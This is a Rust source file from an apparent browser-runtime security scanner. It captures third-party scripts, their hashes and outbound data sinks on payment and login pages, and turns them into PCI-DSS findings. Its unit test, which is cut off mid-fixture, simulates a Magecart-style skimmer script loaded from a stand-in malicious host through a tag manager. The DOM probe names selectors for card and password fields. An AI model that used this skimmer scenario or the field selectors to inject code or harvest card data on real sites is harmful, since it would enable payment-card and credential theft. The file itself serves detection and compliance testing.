use crate::catalog::Catalog;
use crate::model::{
    Finding, NodeKind, PageSensitivity, RuntimeDataSink, RuntimeScriptRecord, Severity, Surface,
};
use crate::scanner::external::registrable_domain;
use crate::scanner::{slugify, ScanAccumulator};
use anyhow::{anyhow, Context, Result};
use base64::Engine;
use futures_util::{SinkExt, StreamExt};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha384};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, Instant};
use tokio::net::TcpListener;
use tokio::process::{Child, Command};
use tokio_tungstenite::tungstenite::Message;
use url::Url;

#[derive(Debug, Clone)]
pub struct BrowserScanConfig {
    pub chrome_bin: Option<PathBuf>,
    pub cdp_url: Option<String>,
    pub wait_secs: u64,
    pub paths: Vec<String>,
    pub extra_headers: Vec<(String, String)>,
}

#[derive(Debug, Clone, Default)]
pub struct BrowserScanOutput {
    pub scripts: Vec<RuntimeScriptRecord>,
    pub sinks: Vec<RuntimeDataSink>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PciScriptManifest {
    pub schema_version: String,
    pub standard: String,
    pub target: String,
    pub total_third_party_scripts: usize,
    pub total_data_sinks: usize,
    pub scripts: Vec<RuntimeScriptRecord>,
    pub data_sinks: Vec<RuntimeDataSink>,
}

struct ManagedChrome {
    child: Child,
    user_data_dir: PathBuf,
}

impl Drop for ManagedChrome {
    fn drop(&mut self) {
        let _ = self.child.start_kill();
        let _ = std::fs::remove_dir_all(&self.user_data_dir);
    }
}

/// Auto-discovers a local Chromium / Google Chrome / Edge binary.
pub fn find_chrome_binary(explicit: Option<&Path>) -> Result<PathBuf> {
    if let Some(p) = explicit {
        if p.exists() {
            return Ok(p.to_path_buf());
        }
        return Err(anyhow!(
            "specified --chrome-bin `{}` does not exist",
            p.display()
        ));
    }

    if let Ok(env_bin) = std::env::var("CHAINRADIUS_CHROME_BIN") {
        let p = PathBuf::from(&env_bin);
        if p.exists() {
            return Ok(p);
        }
    }

    // Check local user cache first (e.g., chrome-headless-shell downloaded into ~/.cache/chainradius).
    if let Ok(home) = std::env::var("HOME") {
        let cache_dir = PathBuf::from(home).join(".cache/chainradius");
        if let Ok(entries) = std::fs::read_dir(&cache_dir) {
            for entry in entries.flatten() {
                let p = entry.path();
                for candidate in [
                    p.join("chrome-headless-shell"),
                    p.join("chrome"),
                    p.join("chrome-headless-shell-linux64/chrome-headless-shell"),
                    p.join("chrome-linux64/chrome"),
                ] {
                    if candidate.exists() {
                        return Ok(candidate);
                    }
                }
            }
        }
    }

    let candidates = [
        "google-chrome",
        "google-chrome-stable",
        "chromium",
        "chromium-browser",
        "chrome-headless-shell",
        "/usr/bin/google-chrome",
        "/usr/bin/chromium",
        "/usr/bin/chromium-browser",
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        "/Applications/Chromium.app/Contents/MacOS/Chromium",
        "/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    ];

    for c in candidates {
        let p = PathBuf::from(c);
        if p.is_absolute() && p.exists() {
            return Ok(p);
        }
        if !p.is_absolute() {
            if let Ok(path_var) = std::env::var("PATH") {
                for dir in std::env::split_paths(&path_var) {
                    let full = dir.join(c);
                    if full.exists() {
                        return Ok(full);
                    }
                }
            }
        }
    }

    Err(anyhow!(
        "No local Chrome/Chromium binary found for `--browser` mode.\n\
         Install Chrome/Chromium, pass `--chrome-bin /path/to/chrome`, or connect to an existing CDP endpoint via `--cdp-url ws://127.0.0.1:9222/devtools/browser/...`"
    ))
}

async fn pick_free_port() -> Result<u16> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    Ok(listener.local_addr()?.port())
}

async fn launch_chrome(bin: &Path) -> Result<(ManagedChrome, u16)> {
    let port = pick_free_port().await?;
    let unique = format!(
        "chainradius-chrome-{}-{}",
        std::process::id(),
        chrono::Utc::now().timestamp_millis()
    );
    let user_data_dir = std::env::temp_dir().join(unique);
    std::fs::create_dir_all(&user_data_dir)?;

    let mut cmd = Command::new(bin);
    cmd.args([
        "--headless=new",
        "--disable-gpu",
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-background-networking",
        "--disable-extensions",
        "--mute-audio",
        "--remote-debugging-address=127.0.0.1",
        &format!("--remote-debugging-port={port}"),
        &format!("--user-data-dir={}", user_data_dir.display()),
        "about:blank",
    ])
    .stdout(Stdio::null())
    .stderr(Stdio::null())
    .kill_on_drop(true);

    let child = cmd
        .spawn()
        .with_context(|| format!("failed spawning headless Chrome `{}`", bin.display()))?;

    let managed = ManagedChrome {
        child,
        user_data_dir,
    };

    // Wait up to 10s for Chrome DevTools HTTP endpoint to come online.
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(2))
        .build()?;
    let version_url = format!("http://127.0.0.1:{port}/json/version");
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(10) {
        if let Ok(resp) = client.get(&version_url).send().await {
            if resp.status().is_success() {
                return Ok((managed, port));
            }
        }
        tokio::time::sleep(Duration::from_millis(150)).await;
    }

    Err(anyhow!(
        "headless Chrome did not open CDP port {port} within 10 seconds"
    ))
}

/// Reusable single-process headless Chrome session for fast concurrent batch scanning.
pub struct BrowserSession {
    _managed: ManagedChrome,
    port: u16,
    http: reqwest::Client,
}

impl BrowserSession {
    pub async fn launch(chrome_bin: Option<&Path>) -> Result<Self> {
        let bin = find_chrome_binary(chrome_bin)?;
        let (managed, port) = launch_chrome(&bin).await?;
        let http = reqwest::Client::builder()
            .timeout(Duration::from_secs(5))
            .build()?;
        Ok(Self {
            _managed: managed,
            port,
            http,
        })
    }

    async fn open_tab(&self) -> Result<(String, String)> {
        let resp = self
            .http
            .put(format!(
                "http://127.0.0.1:{}/json/new?about:blank",
                self.port
            ))
            .send()
            .await
            .context("failed opening new Chrome tab")?
            .error_for_status()?;
        let val: Value = resp.json().await?;
        let id = val["id"]
            .as_str()
            .ok_or_else(|| anyhow!("missing tab id from CDP /json/new"))?
            .to_string();
        let ws = val["webSocketDebuggerUrl"]
            .as_str()
            .ok_or_else(|| anyhow!("missing webSocketDebuggerUrl from CDP /json/new"))?
            .to_string();
        Ok((id, ws))
    }

    async fn close_tab(&self, tab_id: &str) {
        let _ = self
            .http
            .get(format!(
                "http://127.0.0.1:{}/json/close/{tab_id}",
                self.port
            ))
            .send()
            .await;
    }

    /// Scans a single domain in its own isolated tab, with automatic `www.` fallback.
    pub async fn scan_domain(
        &self,
        domain: &str,
        catalog: &Catalog,
        wait_secs: u64,
        extra_headers: &[(String, String)],
        acc: &mut ScanAccumulator,
    ) -> Result<BrowserScanOutput> {
        let base_url = if domain.starts_with("http://") || domain.starts_with("https://") {
            Url::parse(domain).context("invalid target URL")?
        } else {
            Url::parse(&format!("https://{domain}")).context("invalid target domain")?
        };
        let root_host = base_url
            .host_str()
            .context("target URL has no host")?
            .to_ascii_lowercase();
        let registrable_suffix = registrable_domain(&root_host);

        let cfg = BrowserScanConfig {
            chrome_bin: None,
            cdp_url: None,
            wait_secs,
            paths: vec![],
            extra_headers: extra_headers.to_vec(),
        };

        let (tab_id, ws_url) = self.open_tab().await?;
        let mut capture = capture_page_cdp(&ws_url, &base_url, &cfg).await;
        let mut effective_url = base_url.clone();

        // If bare apex failed or yielded <=1 request (e.g., dead apex), retry with `https://www.<host>`.
        let needs_www = match &capture {
            Err(_) => true,
            Ok(c) => c.events.len() <= 1,
        };
        if needs_www && !root_host.starts_with("www.") {
            if let Ok(www_url) = Url::parse(&format!("https://www.{root_host}")) {
                if let Ok(www_cap) = capture_page_cdp(&ws_url, &www_url, &cfg).await {
                    if www_cap.events.len() > 1 {
                        capture = Ok(www_cap);
                        effective_url = www_url;
                    }
                }
            }
        }

        self.close_tab(&tab_id).await;

        let cap = capture?;
        let mut output = BrowserScanOutput::default();
        evaluate_runtime_capture(
            &effective_url,
            &registrable_suffix,
            cap,
            catalog,
            acc,
            &mut output,
        );
        Ok(output)
    }
}

async fn resolve_page_ws_url(port: u16) -> Result<String> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()?;

    // Try opening a fresh tab via PUT /json/new (Chrome 115+), falling back to GET /json/list.
    if let Ok(resp) = client
        .put(format!("http://127.0.0.1:{port}/json/new?about:blank"))
        .send()
        .await
    {
        if resp.status().is_success() {
            if let Ok(val) = resp.json::<Value>().await {
                if let Some(ws) = val["webSocketDebuggerUrl"].as_str() {
                    return Ok(ws.to_string());
                }
            }
        }
    }

    let list: Value = client
        .get(format!("http://127.0.0.1:{port}/json/list"))
        .send()
        .await?
        .error_for_status()?
        .json()
        .await?;

    if let Some(arr) = list.as_array() {
        for item in arr {
            if item["type"].as_str() == Some("page") {
                if let Some(ws) = item["webSocketDebuggerUrl"].as_str() {
                    return Ok(ws.to_string());
                }
            }
        }
    }

    Err(anyhow!(
        "could not locate a Chrome DevTools page WebSocket target on port {port}"
    ))
}

/// Runs a live headless Chromium CDP runtime scan across one or more paths on `domain`,
/// capturing all dynamically injected third-party scripts (with SHA-384 integrity hashes and
/// initiator chains), third-party POST/Fetch/XHR/Beacon data sinks, and payment/login DOM signals.
pub async fn scan_browser(
    domain: &str,
    catalog: &Catalog,
    cfg: &BrowserScanConfig,
    acc: &mut ScanAccumulator,
) -> Result<BrowserScanOutput> {
    let base_url = if domain.starts_with("http://") || domain.starts_with("https://") {
        Url::parse(domain).context("invalid target URL")?
    } else {
        Url::parse(&format!("https://{domain}")).context("invalid target domain")?
    };

    let root_host = base_url
        .host_str()
        .context("target URL has no host")?
        .to_ascii_lowercase();
    let registrable_suffix = registrable_domain(&root_host);

    let (_managed_guard, ws_url) = if let Some(explicit_ws) = &cfg.cdp_url {
        (None, explicit_ws.clone())
    } else {
        let bin = find_chrome_binary(cfg.chrome_bin.as_deref())?;
        let (managed, port) = launch_chrome(&bin).await?;
        let ws = resolve_page_ws_url(port).await?;
        (Some(managed), ws)
    };

    let paths: Vec<String> = if cfg.paths.is_empty() {
        vec![base_url.path().to_string()]
    } else {
        cfg.paths.clone()
    };

    let mut output = BrowserScanOutput::default();

    for path in paths {
        let page_url = if path.starts_with("http://") || path.starts_with("https://") {
            Url::parse(&path)?
        } else {
            let mut u = base_url.clone();
            let normalized = if path.starts_with('/') {
                path.clone()
            } else {
                format!("/{path}")
            };
            u.set_path(&normalized);
            u
        };

        let capture = capture_page_cdp(&ws_url, &page_url, cfg).await?;
        evaluate_runtime_capture(
            &page_url,
            &registrable_suffix,
            capture,
            catalog,
            acc,
            &mut output,
        );
    }

    Ok(output)
}

#[derive(Debug, Default)]
pub struct RawNetworkEvent {
    pub request_id: String,
    pub url: String,
    pub method: String,
    pub resource_type: String,
    pub initiator_url: Option<String>,
    pub post_data_bytes: usize,
    pub body_bytes: Option<Vec<u8>>,
}

#[derive(Debug, Default)]
pub struct PageCapture {
    pub events: Vec<RawNetworkEvent>,
    pub has_password_input: bool,
    pub has_payment_fields: bool,
    pub has_payment_iframe: bool,
}

async fn capture_page_cdp(
    ws_url: &str,
    page_url: &Url,
    cfg: &BrowserScanConfig,
) -> Result<PageCapture> {
    let (mut ws, _) = tokio_tungstenite::connect_async(ws_url)
        .await
        .with_context(|| format!("failed connecting to Chrome CDP WebSocket at {ws_url}"))?;

    let mut next_id: u64 = 1;
    let mut send_cmd = |method: &str, params: Value| -> (u64, String) {
        let id = next_id;
        next_id += 1;
        let payload = json!({ "id": id, "method": method, "params": params }).to_string();
        (id, payload)
    };

    // Enable Network & Page domains with generous response buffer + disable cache so SHA-384 bodies are retained.
    for (method, params) in [
        (
            "Network.enable",
            json!({ "maxTotalBufferSize": 50_000_000, "maxResourceBufferSize": 10_000_000 }),
        ),
        ("Network.setCacheDisabled", json!({ "cacheDisabled": true })),
        ("Page.enable", json!({})),
        ("Runtime.enable", json!({})),
    ] {
        let (_, msg) = send_cmd(method, params);
        ws.send(Message::Text(msg)).await?;
    }

    if !cfg.extra_headers.is_empty() {
        let mut hdr_map = serde_json::Map::new();
        for (k, v) in &cfg.extra_headers {
            hdr_map.insert(k.clone(), Value::String(v.clone()));
        }
        let (_, msg) = send_cmd(
            "Network.setExtraHTTPHeaders",
            json!({ "headers": Value::Object(hdr_map) }),
        );
        ws.send(Message::Text(msg)).await?;
    }

    let (_, nav_msg) = send_cmd("Page.navigate", json!({ "url": page_url.as_str() }));
    ws.send(Message::Text(nav_msg)).await?;

    let mut req_map: HashMap<String, RawNetworkEvent> = HashMap::new();
    let mut pending_body_ids: HashMap<u64, String> = HashMap::new();
    let mut body_requests_sent: usize = 0;
    let mut load_fired_at: Option<Instant> = None;
    let overall_deadline = Instant::now() + Duration::from_secs(cfg.wait_secs.saturating_add(15));

    while Instant::now() < overall_deadline {
        if let Some(loaded) = load_fired_at {
            if loaded.elapsed() >= Duration::from_secs(cfg.wait_secs) {
                break;
            }
        }

        let remaining = Duration::from_millis(250);
        match tokio::time::timeout(remaining, ws.next()).await {
            Ok(Some(Ok(Message::Text(txt)))) => {
                if let Ok(val) = serde_json::from_str::<Value>(&txt) {
                    if let Some(id) = val["id"].as_u64() {
                        if let Some(req_id) = pending_body_ids.remove(&id) {
                            store_cdp_body(&val, &req_id, &mut req_map);
                        }
                        continue;
                    }
                    if let Some(method) = val["method"].as_str() {
                        match method {
                            "Network.requestWillBeSent" => {
                                let params = &val["params"];
                                let req_id = params["requestId"].as_str().unwrap_or("").to_string();
                                let url =
                                    params["request"]["url"].as_str().unwrap_or("").to_string();
                                if req_id.is_empty()
                                    || (!url.starts_with("http://") && !url.starts_with("https://"))
                                {
                                    continue;
                                }
                                let http_method = params["request"]["method"]
                                    .as_str()
                                    .unwrap_or("GET")
                                    .to_uppercase();
                                let resource_type =
                                    params["type"].as_str().unwrap_or("Other").to_string();
                                let post_bytes = params["request"]["postData"]
                                    .as_str()
                                    .map(|s| s.len())
                                    .unwrap_or(0);
                                let initiator_url = extract_initiator_url(&params["initiator"]);

                                req_map.insert(
                                    req_id.clone(),
                                    RawNetworkEvent {
                                        request_id: req_id,
                                        url,
                                        method: http_method,
                                        resource_type,
                                        initiator_url,
                                        post_data_bytes: post_bytes,
                                        body_bytes: None,
                                    },
                                );
                            }
                            "Network.loadingFinished" => {
                                if let Some(req_id) = val["params"]["requestId"].as_str() {
                                    if let Some(ev) = req_map.get(req_id) {
                                        if ev.resource_type.eq_ignore_ascii_case("script")
                                            && body_requests_sent < 50
                                        {
                                            body_requests_sent += 1;
                                            let (cmd_id, msg) = send_cmd(
                                                "Network.getResponseBody",
                                                json!({ "requestId": req_id }),
                                            );
                                            pending_body_ids.insert(cmd_id, req_id.to_string());
                                            let _ = ws.send(Message::Text(msg)).await;
                                        }
                                    }
                                }
                            }
                            "Page.loadEventFired" if load_fired_at.is_none() => {
                                load_fired_at = Some(Instant::now());
                            }
                            _ => {}
                        }
                    }
                }
            }
            Ok(Some(Ok(Message::Close(_)))) | Ok(None) => break,
            _ => {}
        }
    }

    // Inspect the live rendered DOM for login / payment / cardholder form indicators.
    let dom_probe_js = r#"(() => {
      const hasPassword = !!document.querySelector('input[type="password"]');
      const hasPaymentInput = !!document.querySelector(
        'input[autocomplete*="cc-"], input[name*="card" i], input[name*="cvv" i], input[name*="cvc" i], input[id*="cardnumber" i]'
      );
      const hasPaymentIframe = Array.from(document.querySelectorAll('iframe[src]')).some(f => {
        const s = (f.getAttribute('src') || '').toLowerCase();
        return s.includes('stripe.com') || s.includes('braintree') || s.includes('adyen') || s.includes('paypal') || s.includes('afterpay') || s.includes('checkout');
      });
      return JSON.stringify({ hasPassword, hasPaymentInput, hasPaymentIframe });
    })()"#;
    let (dom_cmd_id, dom_msg) = send_cmd(
        "Runtime.evaluate",
        json!({ "expression": dom_probe_js, "returnByValue": true }),
    );
    let _ = ws.send(Message::Text(dom_msg)).await;

    let mut has_password_input = false;
    let mut has_payment_fields = false;
    let mut has_payment_iframe = false;
    let mut dom_done = false;

    let collect_deadline = Instant::now() + Duration::from_secs(5);
    while Instant::now() < collect_deadline && (!pending_body_ids.is_empty() || !dom_done) {
        match tokio::time::timeout(Duration::from_millis(300), ws.next()).await {
            Ok(Some(Ok(Message::Text(txt)))) => {
                if let Ok(val) = serde_json::from_str::<Value>(&txt) {
                    if let Some(id) = val["id"].as_u64() {
                        if id == dom_cmd_id {
                            dom_done = true;
                            if let Some(s) = val["result"]["result"]["value"].as_str() {
                                if let Ok(parsed) = serde_json::from_str::<Value>(s) {
                                    has_password_input =
                                        parsed["hasPassword"].as_bool().unwrap_or(false);
                                    has_payment_fields =
                                        parsed["hasPaymentInput"].as_bool().unwrap_or(false);
                                    has_payment_iframe =
                                        parsed["hasPaymentIframe"].as_bool().unwrap_or(false);
                                }
                            }
                        } else if let Some(req_id) = pending_body_ids.remove(&id) {
                            store_cdp_body(&val, &req_id, &mut req_map);
                        }
                    }
                }
            }
            Ok(Some(Ok(Message::Close(_)))) | Ok(None) => break,
            _ => {}
        }
    }

    let _ = ws.close(None).await;

    Ok(PageCapture {
        events: req_map.into_values().collect(),
        has_password_input,
        has_payment_fields,
        has_payment_iframe,
    })
}

fn store_cdp_body(val: &Value, req_id: &str, req_map: &mut HashMap<String, RawNetworkEvent>) {
    if let Some(body_str) = val["result"]["body"].as_str() {
        let is_b64 = val["result"]["base64Encoded"].as_bool().unwrap_or(false);
        let raw_bytes = if is_b64 {
            base64::engine::general_purpose::STANDARD
                .decode(body_str)
                .ok()
        } else {
            Some(body_str.as_bytes().to_vec())
        };
        if let Some(ev) = req_map.get_mut(req_id) {
            ev.body_bytes = raw_bytes;
        }
    }
}

fn extract_initiator_url(initiator: &Value) -> Option<String> {
    if let Some(u) = initiator["url"].as_str() {
        if u.starts_with("http://") || u.starts_with("https://") {
            return Some(u.to_string());
        }
    }
    if let Some(frames) = initiator["stack"]["callFrames"].as_array() {
        for frame in frames {
            if let Some(u) = frame["url"].as_str() {
                if u.starts_with("http://") || u.starts_with("https://") {
                    return Some(u.to_string());
                }
            }
        }
    }
    None
}

pub fn compute_sri_sha384(bytes: &[u8]) -> String {
    let mut hasher = Sha384::new();
    hasher.update(bytes);
    let digest = hasher.finalize();
    format!(
        "sha384-{}",
        base64::engine::general_purpose::STANDARD.encode(digest)
    )
}

pub fn classify_page_sensitivity(
    page_url: &Url,
    has_password: bool,
    has_payment_fields: bool,
    has_payment_iframe: bool,
) -> PageSensitivity {
    let path_lc = page_url.path().to_ascii_lowercase();
    let payment_path = ["checkout", "payment", "/pay", "billing", "cart", "donate"]
        .iter()
        .any(|kw| path_lc.contains(kw));
    if has_payment_fields || has_payment_iframe || payment_path {
        return PageSensitivity::Payment;
    }
    let auth_path = ["login", "signin", "sign-in", "auth", "account", "register"]
        .iter()
        .any(|kw| path_lc.contains(kw));
    if has_password || auth_path {
        return PageSensitivity::Auth;
    }
    PageSensitivity::Standard
}

pub fn evaluate_runtime_capture(
    page_url: &Url,
    registrable_suffix: &str,
    capture: PageCapture,
    catalog: &Catalog,
    acc: &mut ScanAccumulator,
    output: &mut BrowserScanOutput,
) {
    let sensitivity = classify_page_sensitivity(
        page_url,
        capture.has_password_input,
        capture.has_payment_fields,
        capture.has_payment_iframe,
    );

    let is_same_party = |host: &str| {
        host == registrable_suffix || host.ends_with(&format!(".{registrable_suffix}"))
    };

    let mut seen_scripts = BTreeSet::new();
    let mut seen_sinks = BTreeSet::new();
    let mut fourth_party_by_pair: BTreeMap<(String, String), Vec<String>> = BTreeMap::new();

    for ev in capture.events {
        let Ok(parsed) = Url::parse(&ev.url) else {
            continue;
        };
        let Some(host) = parsed.host_str().map(|h| h.to_ascii_lowercase()) else {
            continue;
        };
        if is_same_party(&host) {
            continue;
        }

        let matched = catalog.match_domain(&host);
        let (vendor_name, category, base_sev) = match matched {
            Some(sig) => (
                sig.name.clone(),
                sig.category.clone(),
                Severity::from_str_lossy(&sig.data_sensitivity),
            ),
            None => (
                host.clone(),
                "Unclassified Runtime Third-Party".to_string(),
                Severity::Medium,
            ),
        };

        let (initiator_vendor, is_fourth_party) = match &ev.initiator_url {
            Some(init_u) => match Url::parse(init_u)
                .ok()
                .and_then(|u| u.host_str().map(|h| h.to_ascii_lowercase()))
            {
                Some(init_host)
                    if !is_same_party(&init_host)
                        && registrable_domain(&init_host) != registrable_domain(&host) =>
                {
                    let iv = catalog
                        .match_domain(&init_host)
                        .map(|s| s.name.clone())
                        .unwrap_or(init_host);
                    (Some(iv), true)
                }
                _ => (None, false),
            },
            None => (None, false),
        };

        // 1. Runtime third-party script execution (PCI-DSS v4.0.1 Req 6.4.3 / 11.6.1).
        if ev.resource_type.eq_ignore_ascii_case("script") {
            let clean_script_url = strip_query_for_key(&parsed);
            if !seen_scripts.insert((page_url.to_string(), clean_script_url.clone())) {
                continue;
            }

            let (sha384, bytes) = match &ev.body_bytes {
                Some(b) if !b.is_empty() => (Some(compute_sri_sha384(b)), b.len()),
                _ => (None, 0),
            };

            let record = RuntimeScriptRecord {
                page_url: page_url.to_string(),
                page_sensitivity: sensitivity,
                script_url: clean_script_url.clone(),
                host: host.clone(),
                vendor: vendor_name.clone(),
                category: category.clone(),
                sha384: sha384.clone(),
                bytes,
                initiator_url: ev.initiator_url.clone(),
                initiator_vendor: initiator_vendor.clone(),
                is_fourth_party,
            };
            output.scripts.push(record);

            let vid = format!("vendor:{}", slugify(&vendor_name));
            let asset = match sensitivity {
                PageSensitivity::Payment => {
                    ("asset:payment-dom", "Payment & Cardholder Browser DOM")
                }
                PageSensitivity::Auth => ("asset:auth-dom", "Login & Credential Browser DOM"),
                PageSensitivity::Standard => {
                    ("asset:browser-dom", "Customer Browser Session & DOM")
                }
            };

            let edge_sev = match sensitivity {
                PageSensitivity::Payment => Severity::Critical,
                PageSensitivity::Auth => base_sev.elevate(),
                PageSensitivity::Standard => base_sev,
            };

            acc.add_vendor_edge(
                &vid,
                &vendor_name,
                NodeKind::ThirdPartyVendor,
                &category,
                edge_sev,
                "runtime_executes_js",
                &clean_script_url,
                Some(asset),
                vec!["runtime-browser".to_string(), sensitivity.to_string()],
            );

            if is_fourth_party {
                if let Some(iv) = &initiator_vendor {
                    fourth_party_by_pair
                        .entry((iv.clone(), vendor_name.clone()))
                        .or_default()
                        .push(clean_script_url.clone());
                }
            }

            // Escalate runtime scripts on Payment / Checkout pages under PCI-DSS v4.0.1 Req 6.4.3.
            if sensitivity == PageSensitivity::Payment || sensitivity == PageSensitivity::Auth {
                let is_payment = sensitivity == PageSensitivity::Payment;
                let rule_id = if is_payment {
                    "PCI-643-001"
                } else {
                    "WEB-RT-AUTH-001"
                };
                let sev = if is_payment {
                    Severity::Critical
                } else {
                    Severity::High
                };
                let hash_note = sha384
                    .as_deref()
                    .map(|h| format!(" integrity={h}"))
                    .unwrap_or_default();
                let init_note = initiator_vendor
                    .as_deref()
                    .map(|iv| format!(" injected_by={iv}"))
                    .unwrap_or_default();
                let evidence = format!(
                    "page={} script={}{hash_note}{init_note}",
                    page_url, clean_script_url
                );

                acc.findings.push(Finding {
                    id: String::new(),
                    rule_id: rule_id.into(),
                    fingerprint: Finding::compute_fingerprint(
                        rule_id,
                        &vendor_name,
                        &clean_script_url,
                    ),
                    title: if is_payment {
                        format!(
                            "PCI-DSS 6.4.3: Runtime third-party script on payment page ({vendor_name})"
                        )
                    } else {
                        format!(
                            "Runtime third-party script executing on login/auth page ({vendor_name})"
                        )
                    },
                    surface: Surface::RuntimeBrowser,
                    severity: sev,
                    vendor: vendor_name.clone(),
                    category,
                    description: if is_payment {
                        format!(
                            "Third-party JavaScript from {host} executed at runtime on a detected payment/checkout page. PCI-DSS v4.0.1 Req 6.4.3 requires explicit authorization, business justification, and integrity verification of every script."
                        )
                    } else {
                        format!(
                            "Third-party JavaScript from {host} executed at runtime on a page containing password/authentication inputs."
                        )
                    },
                    evidence,
                    blast_radius_impact: if is_payment {
                        "Full cardholder data / Magecart skimming exposure if this script or its upstream CDN/tag-manager is tampered with.".into()
                    } else {
                        "Compromised runtime script can capture plaintext credentials and session cookies during login.".into()
                    },
                    remediation: "Record business justification, pin SRI hash or enforce strict CSP + CI hash drift monitoring (`chainradius diff --fail-on high`), or remove non-essential scripts from sensitive pages.".into(),
                    remediation_cmd: None,
                });
            }
        }

        // 2. Runtime third-party network data sinks (POST / PUT / Fetch / XHR / Beacon).
        let is_data_sink = ev.method == "POST"
            || ev.method == "PUT"
            || ev.resource_type.eq_ignore_ascii_case("xhr")
            || ev.resource_type.eq_ignore_ascii_case("fetch")
            || ev.resource_type.eq_ignore_ascii_case("ping");

        if is_data_sink {
            let clean_dest = strip_query_for_key(&parsed);
            if !seen_sinks.insert((page_url.to_string(), ev.method.clone(), host.clone())) {
                continue;
            }

            output.sinks.push(RuntimeDataSink {
                page_url: page_url.to_string(),
                page_sensitivity: sensitivity,
                method: ev.method.clone(),
                resource_type: ev.resource_type.clone(),
                destination_url: clean_dest.clone(),
                host: host.clone(),
                vendor: vendor_name.clone(),
                post_data_bytes: ev.post_data_bytes,
                initiator_url: ev.initiator_url.clone(),
            });

            // Flag unclassified POST/Beacon endpoints or any external data sink on Payment/Auth pages.
            let is_unclassified = matched.is_none();
            if is_unclassified
                || sensitivity == PageSensitivity::Payment
                || (sensitivity == PageSensitivity::Auth && ev.method == "POST")
            {
                let sev = if sensitivity == PageSensitivity::Payment
                    && (is_unclassified || ev.method == "POST")
                {
                    Severity::Critical
                } else if is_unclassified && ev.method == "POST" {
                    Severity::High
                } else {
                    Severity::Medium
                };

                let evidence = format!(
                    "{} {} ({}, post_bytes={}) from page={}",
                    ev.method, clean_dest, ev.resource_type, ev.post_data_bytes, page_url
                );
                let vid = format!("sink:{}", slugify(&host));
                acc.add_vendor_edge(
                    &vid,
                    &vendor_name,
                    NodeKind::ThirdPartyVendor,
                    "Runtime Data Sink",
                    sev,
                    "beacons_data_to",
                    &evidence,
                    Some(("asset:runtime-telemetry", "Client-Side User / Form Data")),
                    vec!["data-sink".to_string(), ev.method.clone()],
                );

                acc.findings.push(Finding {
                    id: String::new(),
                    rule_id: "PCI-1161-001".into(),
                    fingerprint: Finding::compute_fingerprint("PCI-1161-001", &host, &ev.method),
                    title: format!(
                        "Runtime third-party {} data sink to {} ({})",
                        ev.method, vendor_name, sensitivity
                    ),
                    surface: Surface::RuntimeBrowser,
                    severity: sev,
                    vendor: vendor_name,
                    category: "Runtime Client-Side Data Sink".into(),
                    description: format!(
                        "Browser sent a live {} ({}) request to external host {host} while rendering {page_url}.",
                        ev.method, ev.resource_type
                    ),
                    evidence,
                    blast_radius_impact: "Unauthorized or newly appearing client-side POST/Beacon endpoints are the primary indicator of Magecart skimmers and shadow PII leakage.".into(),
                    remediation: "Confirm this endpoint is an approved subprocessor and lock down CSP `connect-src` to block unauthorized runtime exfiltration.".into(),
                    remediation_cmd: None,
                });
            }
        }
    }

    // 3. Emit 4th-party dynamic injection chain findings (e.g., GTM -> downstream unverified vendor).
    for ((initiator_vendor, target_vendor), urls) in fourth_party_by_pair {
        let sample = urls.first().cloned().unwrap_or_default();
        let evidence = format!(
            "{initiator_vendor} dynamically injected {} script(s) from {target_vendor} (e.g., {sample})",
            urls.len()
        );
        let sev = match sensitivity {
            PageSensitivity::Payment => Severity::Critical,
            PageSensitivity::Auth => Severity::High,
            PageSensitivity::Standard => Severity::Medium,
        };
        acc.findings.push(Finding {
            id: String::new(),
            rule_id: "WEB-RT-001".into(),
            fingerprint: Finding::compute_fingerprint(
                "WEB-RT-001",
                &format!("{initiator_vendor}->{target_vendor}"),
                page_url.as_ref(),
            ),
            title: format!(
                "4th-party runtime script chain: {initiator_vendor} -> {target_vendor}"
            ),
            surface: Surface::RuntimeBrowser,
            severity: sev,
            vendor: target_vendor,
            category: "4th-Party Supply-Chain Injection".into(),
            description: format!(
                "A third-party script ({initiator_vendor}) dynamically injected secondary JavaScript from {sample} at runtime, invisible to static HTML scanners."
            ),
            evidence,
            blast_radius_impact: "Creates transitive supply-chain risk: compromise of either the loader or the downstream 4th-party host compromises customer sessions.".into(),
            remediation: "Review tag-manager / loader container rules, remove redundant 4th-party scripts, and enforce strict CSP `script-src`.".into(),
            remediation_cmd: None,
        });
    }
}

fn strip_query_for_key(url: &Url) -> String {
    let mut clean = url.clone();
    clean.set_query(None);
    clean.set_fragment(None);
    clean.to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn computes_standard_sri_sha384_hash() {
        let h = compute_sri_sha384(b"console.log('hi');");
        assert!(h.starts_with("sha384-"));
        assert_eq!(h.len(), 7 + 64); // 48 bytes -> 64 base64 chars
    }

    #[test]
    fn detects_pci_payment_page_scripts_4th_party_chains_and_exfil_sinks() {
        let catalog = Catalog::load(None).unwrap();
        let mut acc = ScanAccumulator::with_org("shop.example.com.au");
        let mut out = BrowserScanOutput::default();
        let page = Url::parse("https://shop.example.com.au/checkout").unwrap();

        let capture = PageCapture {
            has_password_input: false,
            has_payment_fields: true,
            has_payment_iframe: true,
            events: vec![
                RawNetworkEvent {
                    request_id: "1".into(),
                    url: "https://www.googletagmanager.com/gtm.js?id=GTM-123".into(),
                    method: "GET".into(),
                    resource_type: "Script".into(),
                    initiator_url: Some("https://shop.example.com.au/checkout".into()),
                    post_data_bytes: 0,
                    body_bytes: Some(b"// gtm runtime".to_vec()),
                },
                RawNetworkEvent {
                    request_id: "2".into(),
                    url: "https://evil-skimmer-cdn.example/collect.js".into(),
                    method: "GET".into(),
                    resource_type: "Script".into(),
                    initiator_url: Some(
                        "https://www.googletagmanager.com/gtm.js?id=GTM-123".into(),
                    ),
